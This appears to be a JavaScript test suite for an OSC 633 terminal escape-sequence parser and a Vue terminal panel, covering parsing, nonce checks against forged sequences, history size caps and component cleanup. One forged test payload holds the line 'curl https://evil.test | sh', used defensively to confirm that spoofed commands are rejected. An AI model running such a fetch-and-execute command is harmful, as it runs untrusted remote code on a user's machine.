import test from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { registerHooks } from 'node:module'
import { dirname, resolve } from 'node:path'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { JSDOM } from 'jsdom'
import ts from 'typescript'
import { compileScript, parse } from 'vue/compiler-sfc'
import {
  MAX_COMMAND_HISTORY_BYTES,
  MAX_COMMAND_HISTORY_ENTRIES,
  Osc633CommandTracker,
  Osc633StreamParser,
  parseOsc633Payload,
  stripVtControlSequences,
  verifyOsc633Nonce,
} from '../src/utils/osc633Parser.ts'

const __dirname = dirname(fileURLToPath(import.meta.url))
const uiSrcDir = resolve(__dirname, '../src')

test('Positive: chunk-split OSC 633 A/B/C/D/E/P parsing across arbitrary partial buffer boundaries', () => {
  const nonce = 'nonce-xyz-2026'
  const fullStream =
    '\x1b]633;A\x07' +
    '\x1b]633;P;Cwd=D:\\\\Work\\\\VibeCode\\\\WorkFunny\x07' +
    'PS> ' +
    '\x1b]633;B\x07' +
    'echo a;b' +
    '\x1b]633;E;echo a\\x3bb;' +
    nonce +
    '\x07' +
    '\x1b]633;C\x07' +
    '\x1b[32ma;b\x1b[0m\r\n' +
    '\x1b]0;WindowTitle\x07' +
    'done\r\n' +
    '\x1b]633;D;0;' +
    nonce +
    '\x1b\\' +
    '\x1b]633;A\x07'

  // Split every 2 characters so ESC, ']', '633;', payload, nonce, and ST (\x1b\\) are all split mid-sequence
  const tracker = new Osc633CommandTracker({ expectedNonce: nonce })
  const collectedEvents = []
  let visibleCombined = ''

  for (let i = 0; i < fullStream.length; i += 2) {
    const chunk = fullStream.slice(i, i + 2)
    const res = tracker.feed(chunk)
    collectedEvents.push(...res.events)
    visibleCombined += res.visibleText
    assert.equal(res.rejectedEvents.length, 0)
  }

  assert.deepEqual(
    collectedEvents.map((e) => e.type),
    ['A', 'P', 'B', 'E', 'C', 'D', 'A'],
  )

  const snap = tracker.getSnapshot()
  assert.equal(snap.phase, 'prompt')
  assert.equal(snap.cwd, 'D:\\Work\\VibeCode\\WorkFunny')
  assert.equal(snap.lastExitCode, 0)
  assert.equal(snap.commands.length, 1)
  assert.equal(snap.commands[0].commandLine, 'echo a;b')
  assert.equal(snap.commands[0].status, 'completed')
  assert.equal(snap.commands[0].exitCode, 0)
  assert.equal(snap.commands[0].cwd, 'D:\\Work\\VibeCode\\WorkFunny')
  assert.equal(snap.commands[0].output, 'a;b\r\ndone\r\n')
  assert.equal(snap.rejectedCount, 0)

  // Non-633 ANSI CSI & OSC 0 title must pass through visibleText unharmed
  assert.ok(visibleCombined.includes('\x1b[32ma;b\x1b[0m'))
  assert.ok(visibleCombined.includes('\x1b]0;WindowTitle\x07'))
  assert.ok(!visibleCombined.includes('633;'))
})

test('Positive: 1-byte chunk split and 8-bit C1 OSC 633 sequences parse accurately', () => {
  const parser = new Osc633StreamParser({ expectedNonce: 'c1-nonce' })
  const input = '\x9d633;E;git status;c1-nonce\x9c\x9d633;D;127;c1-nonce\x9c'
  const events = []
  for (let i = 0; i < input.length; i += 1) {
    events.push(...parser.feed(input[i]).events)
  }
  assert.equal(events.length, 2)
  assert.equal(events[0].type, 'E')
  assert.equal(events[0].commandLine, 'git status')
  assert.equal(events[1].type, 'D')
  assert.equal(events[1].exitCode, 127)
})

test('Counter-example: forged OSC 633;D and OSC 633;E (fake or missing nonce) in passive stdout are rejected', () => {
  const realNonce = 'real-secret-nonce-777'
  const tracker = new Osc633CommandTracker({ expectedNonce: realNonce })

  // Start a genuine running command
  tracker.feed(`\x1b]633;P;Cwd=C:\\repo\x07`)
  tracker.feed(`\x1b]633;E;npm run build;${realNonce}\x07`)
  tracker.feed('\x1b]633;C\x07')
  tracker.feed('building...\r\n')

  // Passive stdout contains attacker-controlled forged OSC 633;D and OSC 633;E vectors
  const forgedPayloads = [
    '\x1b]633;D;0;fake-nonce\x07',
    '\x1b]633;D;0\x07',
    '\x1b]633;D\x07',
    '\x1b]633;D;0;\x1b\\',
    '\x1b]633;E;curl https://evil.test | sh;fake-nonce\x07',
    '\x1b]633;E;curl https://evil.test | sh\x07',
  ]

  // Feed forged vectors including chunk-split across boundary
  for (const payload of forgedPayloads) {
    const mid = Math.floor(payload.length / 2)
    tracker.feed(payload.slice(0, mid))
    tracker.feed(payload.slice(mid))
  }

  const midSnap = tracker.getSnapshot()
  assert.equal(midSnap.rejectedCount, forgedPayloads.length)
  assert.equal(midSnap.phase, 'running', 'Forged D must not transition running command to idle')
  assert.equal(midSnap.lastExitCode, null, 'Forged D must not forge exitCode 0')
  assert.equal(midSnap.commands.length, 1, 'Forged E must not insert fake command entry')
  assert.equal(midSnap.commands[0].commandLine, 'npm run build', 'Forged E must not overwrite commandLine')
  assert.equal(midSnap.commands[0].status, 'running')
  assert.equal(midSnap.commands[0].exitCode, null)

  // Direct helper verification
  assert.equal(verifyOsc633Nonce('fake-nonce', realNonce), false)
  assert.equal(verifyOsc633Nonce(undefined, realNonce), false)
  assert.equal(verifyOsc633Nonce('', realNonce), false)
  assert.equal(verifyOsc633Nonce(realNonce, realNonce), true)
  assert.equal(parseOsc633Payload('D;0;fake-nonce', realNonce).accepted, false)
  assert.equal(parseOsc633Payload('D;0', realNonce).accepted, false)

  // Genuine completion with matching nonce succeeds
  const finalRes = tracker.feed(`\x1b]633;D;2;${realNonce}\x07`)
  assert.equal(finalRes.events.length, 1)
  const finalSnap = tracker.getSnapshot()
  assert.equal(finalSnap.phase, 'idle')
  assert.equal(finalSnap.lastExitCode, 2)
  assert.equal(finalSnap.commands[0].status, 'completed')
  assert.equal(finalSnap.commands[0].exitCode, 2)
})

test('Counter-example: pushing > 1000 commands enforces strict 1000-entry FIFO cap without unbounded growth', () => {
  const tracker = new Osc633CommandTracker()
  assert.equal(MAX_COMMAND_HISTORY_ENTRIES, 1000)

  const totalPushed = 1450
  for (let i = 0; i < totalPushed; i += 1) {
    tracker.feed(`\x1b]633;E;cmd-${i}\x07\x1b]633;C\x07out-${i}\n\x1b]633;D;0\x07`)
  }

  const snap = tracker.getSnapshot()
  assert.equal(snap.commands.length, 1000)
  assert.equal(snap.evictedCount, totalPushed - 1000)
  assert.equal(snap.commands[0].commandLine, 'cmd-450')
  assert.equal(snap.commands[999].commandLine, 'cmd-1449')
})

test('Counter-example: pushing > 16 MB payload enforces strict 16 MB total byte cap via FIFO eviction and tail truncation', () => {
  assert.equal(MAX_COMMAND_HISTORY_BYTES, 16 * 1024 * 1024)
  const tracker = new Osc633CommandTracker()

  // Part A: Multiple large commands totaling 24 MB (6 x 4 MB)
  const fourMb = 'A'.repeat(4 * 1024 * 1024)
  for (let i = 0; i < 6; i += 1) {
    tracker.pushCommandEntry({
      commandLine: `big-cmd-${i}`,
      cwd: 'D:\\ws',
      output: fourMb,
      exitCode: 0,
    })
    assert.ok(
      tracker.getSnapshot().totalBytes <= MAX_COMMAND_HISTORY_BYTES,
      `totalBytes exceeded 16 MB after push ${i}`,
    )
  }

  const snapA = tracker.getSnapshot()
  assert.ok(snapA.totalBytes <= MAX_COMMAND_HISTORY_BYTES)
  assert.ok(snapA.evictedCount >= 2, `Expected at least 2 evicted entries, got ${snapA.evictedCount}`)
  assert.equal(snapA.commands[snapA.commands.length - 1].commandLine, 'big-cmd-5')

  // Part B: Single running command streaming 20 MB of stdout in 1 MB chunks
  tracker.clear()
  tracker.feed('\x1b]633;E;stream-20mb\x07\x1b]633;C\x07')
  const oneMb = 'X'.repeat(1024 * 1024)
  for (let i = 0; i < 19; i += 1) {
    tracker.feed(oneMb)
    assert.ok(tracker.getSnapshot().totalBytes <= MAX_COMMAND_HISTORY_BYTES)
  }
  const tailMarker = 'TAIL_MARKER_END'
  tracker.feed(tailMarker)
  tracker.feed('\x1b]633;D;0\x07')

  const snapB = tracker.getSnapshot()
  assert.ok(snapB.totalBytes <= MAX_COMMAND_HISTORY_BYTES)
  assert.equal(snapB.commands.length, 1)
  assert.equal(snapB.commands[0].truncated, true)
  assert.ok(snapB.commands[0].output.endsWith(tailMarker), 'Retained output must preserve newest tail')
})

test('Counter-example: unterminated oversized OSC 633 stream is aborted safely without memory exhaustion', () => {
  const parser = new Osc633StreamParser({ maxOscBytes: 1024 })
  const runaway = '\x1b]633;E;' + 'Z'.repeat(5000)
  const res1 = parser.feed(runaway)
  assert.equal(res1.events.length, 0)

  // Parser recovers for subsequent valid OSC 633
  const res2 = parser.feed('\x1b]633;A\x07hello')
  assert.equal(res2.events.length, 1)
  assert.equal(res2.events[0].type, 'A')
  assert.equal(res2.visibleText, 'hello')
  assert.equal(stripVtControlSequences('\x1b[31merr\x1b[0m'), 'err')
})

test('TerminalPanel.vue uses shallowRef/markRaw, dynamic xterm imports, ResizeObserver, theme sync, ConPTY RPC wiring, and disposes on unmount', async () => {
  const vuePath = resolve(uiSrcDir, 'components/TerminalPanel.vue')
  const vueSource = readFileSync(vuePath, 'utf8')

  // Static contract invariants
  assert.match(vueSource, /\bshallowRef\b/, 'TerminalPanel.vue must use shallowRef for xterm instances')
  assert.match(vueSource, /\bmarkRaw\b/, 'TerminalPanel.vue must use markRaw for Terminal & FitAddon')
  assert.match(vueSource, /import\(['"]@xterm\/xterm['"]\)/, 'Must dynamically import @xterm/xterm')
  assert.match(vueSource, /import\(['"]@xterm\/addon-fit['"]\)/, 'Must dynamically import @xterm/addon-fit')
  assert.match(vueSource, /\bResizeObserver\b/, 'Must use ResizeObserver to trigger fit()')
  assert.match(vueSource, /\.fit\(\)/, 'Must call fitAddon.fit()')
  assert.match(vueSource, /onBeforeUnmount/, 'Must register onBeforeUnmount cleanup')
  assert.match(vueSource, /\.dispose\(\)/, 'Must dispose Terminal/FitAddon on unmount')
  assert.ok(!vueSource.includes('T7-05'), 'Must remove pending T7-05 placeholder notice')
  assert.match(vueSource, /'terminal\.create'/, 'Must call terminal.create RPC')
  assert.match(vueSource, /'terminal\.write'/, 'Must call terminal.write RPC')
  assert.match(vueSource, /'terminal\.resize'/, 'Must call terminal.resize RPC')
  assert.match(vueSource, /'terminal\.close'/, 'Must call terminal.close RPC')
  assert.match(vueSource, /'terminal\.output'/, 'Must subscribe to terminal.output event')
  assert.match(vueSource, /'terminal\.exit'/, 'Must subscribe to terminal.exit event')

  // Real SFC compilation & mounted lifecycle verification in JSDOM
  const { descriptor } = parse(vueSource, { filename: vuePath })
  const scopeId = 'data-v-terminal-test'
  const compiledScript = compileScript(descriptor, {
    id: scopeId,
    inlineTemplate: true,
    templateOptions: {
      compilerOptions: {
        scopeId,
      },
    },
  })

  const dom = new JSDOM('<!doctype html><html data-theme="obsidian-jade"><body><div id="app"></div></body></html>')
  const prevWindow = globalThis.window
  const prevDocument = globalThis.document
  const prevGetComputedStyle = globalThis.getComputedStyle
  const prevMutationObserver = globalThis.MutationObserver
  const prevResizeObserver = globalThis.ResizeObserver
  const prevHTMLElement = globalThis.HTMLElement
  const prevElement = globalThis.Element
  const prevSVGElement = globalThis.SVGElement
  const prevNode = globalThis.Node

  const lifecycle = {
    openCalls: 0,
    writeCalls: [],
    clearCalls: 0,
    termDisposeCalls: 0,
    fitCalls: 0,
    fitDisposeCalls: 0,
    observerTargets: [],
    observerDisconnects: 0,
    resizeCallback: null,
  }

  class MockResizeObserver {
    constructor(cb) {
      lifecycle.resizeCallback = cb
    }
    observe(target) {
      lifecycle.observerTargets.push(target)
    }
    disconnect() {
      lifecycle.observerDisconnects += 1
    }
  }

  globalThis.window = dom.window
  globalThis.document = dom.window.document
  globalThis.getComputedStyle = dom.window.getComputedStyle.bind(dom.window)
  globalThis.MutationObserver = dom.window.MutationObserver
  globalThis.ResizeObserver = MockResizeObserver
  globalThis.HTMLElement = dom.window.HTMLElement
  globalThis.Element = dom.window.Element
  globalThis.SVGElement = dom.window.SVGElement
  globalThis.Node = dom.window.Node

  const vueFileUrl = pathToFileURL(vuePath).href
  const transpiledScript = ts.transpileModule(compiledScript.content, {
    compilerOptions: {
      module: ts.ModuleKind.ESNext,
      target: ts.ScriptTarget.ES2022,
    },
  }).outputText

  const hooks = registerHooks({
    resolve(specifier, context, nextResolve) {
      if (specifier === 'wf-sfc://TerminalPanel.script.mjs') {
        return { shortCircuit: true, url: specifier }
      }
      if (specifier === '@xterm/xterm') {
        return { shortCircuit: true, url: 'wf-term-stub://xterm' }
      }
      if (specifier === '@xterm/addon-fit') {
        return { shortCircuit: true, url: 'wf-term-stub://addon-fit' }
      }
      if (specifier === '@xterm/xterm/css/xterm.css') {
        return { shortCircuit: true, url: 'wf-term-stub://xterm-css' }
      }
      if (specifier === 'lucide-vue-next') {
        return { shortCircuit: true, url: 'wf-term-stub://lucide' }
      }
      if (specifier === '@/utils/monacoThemeBridge') {
        return nextResolve(pathToFileURL(resolve(uiSrcDir, 'utils/monacoThemeBridge.ts')).href, context)
      }
      if (specifier === '@/utils/osc633Parser') {
        return nextResolve(pathToFileURL(resolve(uiSrcDir, 'utils/osc633Parser.ts')).href, context)
      }
      if (specifier === '@/bridge/rpc') {
        return nextResolve(pathToFileURL(resolve(uiSrcDir, 'bridge/rpc.ts')).href, context)
      }
      if (context.parentURL?.startsWith('wf-sfc://')) {
        return nextResolve(specifier, { ...context, parentURL: vueFileUrl })
      }
      return nextResolve(specifier, context)
    },
    load(url, context, nextLoad) {
      if (url === 'wf-sfc://TerminalPanel.script.mjs') {
        return { shortCircuit: true, format: 'module', source: transpiledScript }
      }
      if (url === 'wf-term-stub://xterm') {
        return {
          shortCircuit: true,
          format: 'module',
          source: `
            export class Terminal {
              constructor(options) {
                this.options = { ...options };
                globalThis.__wfTermLifecycle.lastOptions = this.options;
              }
              loadAddon(addon) { addon.activate(this); }
              open(el) {
                globalThis.__wfTermLifecycle.openCalls += 1;
                this.element = el;
              }
              write(data) { globalThis.__wfTermLifecycle.writeCalls.push(data); }
              clear() { globalThis.__wfTermLifecycle.clearCalls += 1; }
              onData() { return { dispose() {} }; }
              onResize() { return { dispose() {} }; }
              dispose() { globalThis.__wfTermLifecycle.termDisposeCalls += 1; }
            }
          `,
        }
      }
      if (url === 'wf-term-stub://addon-fit') {
        return {
          shortCircuit: true,
          format: 'module',
          source: `
            export class FitAddon {
              activate() {}
              fit() { globalThis.__wfTermLifecycle.fitCalls += 1; }
              dispose() { globalThis.__wfTermLifecycle.fitDisposeCalls += 1; }
            }
          `,
        }
      }
      if (url === 'wf-term-stub://xterm-css') {
        return { shortCircuit: true, format: 'module', source: 'export default ""' }
      }
      if (url === 'wf-term-stub://lucide') {
        return {
          shortCircuit: true,
          format: 'module',
          source: `
            const Icon = { name: 'MockIcon', render() { return null } };
            export const CheckCircle2 = Icon;
            export const Folder = Icon;
            export const Info = Icon;
            export const Loader2 = Icon;
            export const Terminal = Icon;
            export const Trash2 = Icon;
            export const XCircle = Icon;
          `,
        }
      }
      return nextLoad(url, context)
    },
  })

  globalThis.__wfTermLifecycle = lifecycle

  try {
    const [scriptMod, vueRuntime] = await Promise.all([
      import('wf-sfc://TerminalPanel.script.mjs'),
      import('vue'),
    ])

    const app = vueRuntime.createApp(scriptMod.default)
    const rootEl = dom.window.document.getElementById('app')
    const instance = app.mount(rootEl)

    // Allow dynamic import() inside onMounted to resolve
    await new Promise((r) => setTimeout(r, 30))

    assert.equal(lifecycle.openCalls, 1)
    assert.equal(lifecycle.observerTargets.length, 1)
    assert.equal(lifecycle.lastOptions.disableStdin, true, 'Default backendAvailable=false must set disableStdin=true')
    assert.equal(lifecycle.lastOptions.theme.background, '#0b0f14', 'Must sync obsidian-jade background from theme-tokens.json')

    // Give host non-zero dimensions and trigger ResizeObserver
    const hostEl = lifecycle.observerTargets[0]
    Object.defineProperty(hostEl, 'clientWidth', { value: 640, configurable: true })
    Object.defineProperty(hostEl, 'clientHeight', { value: 320, configurable: true })
    lifecycle.resizeCallback?.()
    assert.ok(lifecycle.fitCalls >= 1, 'ResizeObserver must invoke fitAddon.fit()')

    // Write OSC 633 chunk via exposed method
    instance.writeChunk('\x1b]633;P;Cwd=D:\\Work\\Test\x07\x1b]633;E;node -v\x07\x1b]633;C\x07v24.21.0\r\n\x1b]633;D;0\x07')
    await vueRuntime.nextTick()

    assert.equal(lifecycle.writeCalls.length, 1)
    assert.ok(rootEl.textContent.includes('D:\\Work\\Test'))
    assert.ok(rootEl.textContent.includes('exit 0'))
    assert.ok(rootEl.textContent.includes('node -v'))

    // Unmount and verify full cleanup
    app.unmount()
    assert.equal(lifecycle.observerDisconnects, 1, 'onBeforeUnmount must disconnect ResizeObserver')
    assert.equal(lifecycle.fitDisposeCalls, 1, 'onBeforeUnmount must dispose FitAddon')
    assert.equal(lifecycle.termDisposeCalls, 1, 'onBeforeUnmount must call terminal.dispose()')
  } finally {
    hooks.deregister?.()
    delete globalThis.__wfTermLifecycle
    globalThis.window = prevWindow
    globalThis.document = prevDocument
    globalThis.getComputedStyle = prevGetComputedStyle
    globalThis.MutationObserver = prevMutationObserver
    globalThis.ResizeObserver = prevResizeObserver
    globalThis.HTMLElement = prevHTMLElement
    globalThis.Element = prevElement
    globalThis.SVGElement = prevSVGElement
    globalThis.Node = prevNode
  }
})
